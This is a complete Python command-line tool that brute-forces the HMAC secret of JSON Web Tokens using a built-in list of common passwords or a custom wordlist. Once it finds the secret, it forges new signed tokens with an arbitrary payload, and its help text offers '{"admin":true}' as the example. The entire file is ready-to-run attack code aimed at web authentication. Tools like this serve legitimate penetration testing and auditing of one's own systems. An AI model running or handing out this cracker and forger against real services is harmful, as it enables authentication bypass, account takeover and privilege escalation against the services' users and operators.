#!/usr/bin/env python3
"""
JWT Cracker - Analyze and crack JWT tokens
"""
import argparse
import base64
import json
import hashlib
import hmac

# Common weak secrets
COMMON_SECRETS = [
    "secret", "password", "123456", "12345678", "qwerty", "abc123",
    "monkey", "1234567890", "letmein", "trustno1", "dragon", "baseball",
    "iloveyou", "master", "sunshine", "ashley", "bailey", "passw0rd",
    "shadow", "123123", "654321", "superman", "admin", "welcome",
    "your_secret_key", "jwt_secret", "api_key", "secret_key", "key"
]

def decode_jwt(token: str) -> dict:
    """Decode JWT without verification"""
    try:
        parts = token.split('.')
        if len(parts) != 3:
            raise ValueError("Invalid JWT format")
        
        # Decode header
        header_data = parts[0] + '=' * (4 - len(parts[0]) % 4)
        header = json.loads(base64.urlsafe_b64decode(header_data))
        
        # Decode payload
        payload_data = parts[1] + '=' * (4 - len(parts[1]) % 4)
        payload = json.loads(base64.urlsafe_b64decode(payload_data))
        
        # Signature
        signature = parts[2]
        
        return {
            'header': header,
            'payload': payload,
            'signature': signature,
            'raw_parts': parts
        }
    except Exception as e:
        raise ValueError(f"Failed to decode JWT: {e}")

def sign_jwt(header: dict, payload: dict, secret: str) -> str:
    """Create a JWT signature"""
    # Encode header and payload
    header_encoded = base64.urlsafe_b64encode(
        json.dumps(header, separators=(',', ':')).encode()
    ).decode().rstrip('=')
    
    payload_encoded = base64.urlsafe_b64encode(
        json.dumps(payload, separators=(',', ':')).encode()
    ).decode().rstrip('=')
    
    # Create signature
    message = f"{header_encoded}.{payload_encoded}"
    signature = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), message.encode(), hashlib.sha256).digest()
    ).decode().rstrip('=')
    
    return signature

def crack_jwt_secret(token: str, wordlist: list = None) -> str:
    """Try to crack JWT secret"""
    if wordlist is None:
        wordlist = COMMON_SECRETS
    
    decoded = decode_jwt(token)
    header = decoded['header']
    payload = decoded['payload']
    expected_signature = decoded['signature']
    
    print(f"[*] Attempting to crack secret with {len(wordlist)} candidates...")
    
    for i, secret in enumerate(wordlist):
        if i % 100 == 0:
            print(f"[>] Tested {i}/{len(wordlist)}...", end='\r')
        
        calculated_signature = sign_jwt(header, payload, secret)
        
        if calculated_signature == expected_signature:
            return secret
    
    return None

def create_forged_token(token: str, secret: str, new_payload: dict = None) -> str:
    """Create a forged JWT with modified payload"""
    decoded = decode_jwt(token)
    header = decoded['header']
    
    if new_payload:
        payload = new_payload
    else:
        payload = decoded['payload']
    
    # Create new token
    header_encoded = base64.urlsafe_b64encode(
        json.dumps(header, separators=(',', ':')).encode()
    ).decode().rstrip('=')
    
    payload_encoded = base64.urlsafe_b64encode(
        json.dumps(payload, separators=(',', ':')).encode()
    ).decode().rstrip('=')
    
    signature = sign_jwt(header, payload, secret)
    
    return f"{header_encoded}.{payload_encoded}.{signature}"

def main():
    parser = argparse.ArgumentParser(description="JWT Token Analyzer and Cracker")
    parser.add_argument("token", help="JWT token to analyze")
    parser.add_argument("--crack", action="store_true", help="Attempt to crack the secret")
    parser.add_argument("--wordlist", help="Custom wordlist file for cracking")
    parser.add_argument("--forge", help="Forge new token with JSON payload (e.g., '{\"admin\":true}')")
    parser.add_argument("--secret", help="Known secret for forging")
    
    args = parser.parse_args()
    
    print("[*] JWT Analyzer")
    print("=" * 60)
    
    # Decode and display
    try:
        decoded = decode_jwt(args.token)
        
        print("\n[+] Header:")
        print(json.dumps(decoded['header'], indent=2))
        
        print("\n[+] Payload:")
        print(json.dumps(decoded['payload'], indent=2))
        
        print(f"\n[+] Signature: {decoded['signature']}")
        
    except ValueError as e:
        print(f"[!] Error: {e}")
        return
    
    # Crack secret
    if args.crack:
        print("\n" + "=" * 60)
        print("[*] Attempting to crack secret...")
        
        wordlist = COMMON_SECRETS
        if args.wordlist:
            try:
                with open(args.wordlist, 'r') as f:
                    wordlist = [line.strip() for line in f if line.strip()]
            except FileNotFoundError:
                print(f"[!] Wordlist not found: {args.wordlist}")
                return
        
        secret = crack_jwt_secret(args.token, wordlist)
        
        if secret:
            print(f"\n[!!!] SECRET FOUND: {secret}")
            args.secret = secret  # Use for forging
        else:
            print("\n[-] Secret not found in wordlist")
    
    # Forge token
    if args.forge and args.secret:
        print("\n" + "=" * 60)
        print("[*] Forging new token...")
        
        try:
            new_payload = json.loads(args.forge)
            forged = create_forged_token(args.token, args.secret, new_payload)
            
            print(f"\n[+] Forged Token:")
            print(forged)
            
            print(f"\n[+] New Payload:")
            print(json.dumps(new_payload, indent=2))
            
        except json.JSONDecodeError:
            print("[!] Invalid JSON for payload")
    elif args.forge and not args.secret:
        print("\n[!] Secret required for forging. Use --secret or --crack first")
    
    print("\n" + "=" * 60)

if __name__ == "__main__":
    main()
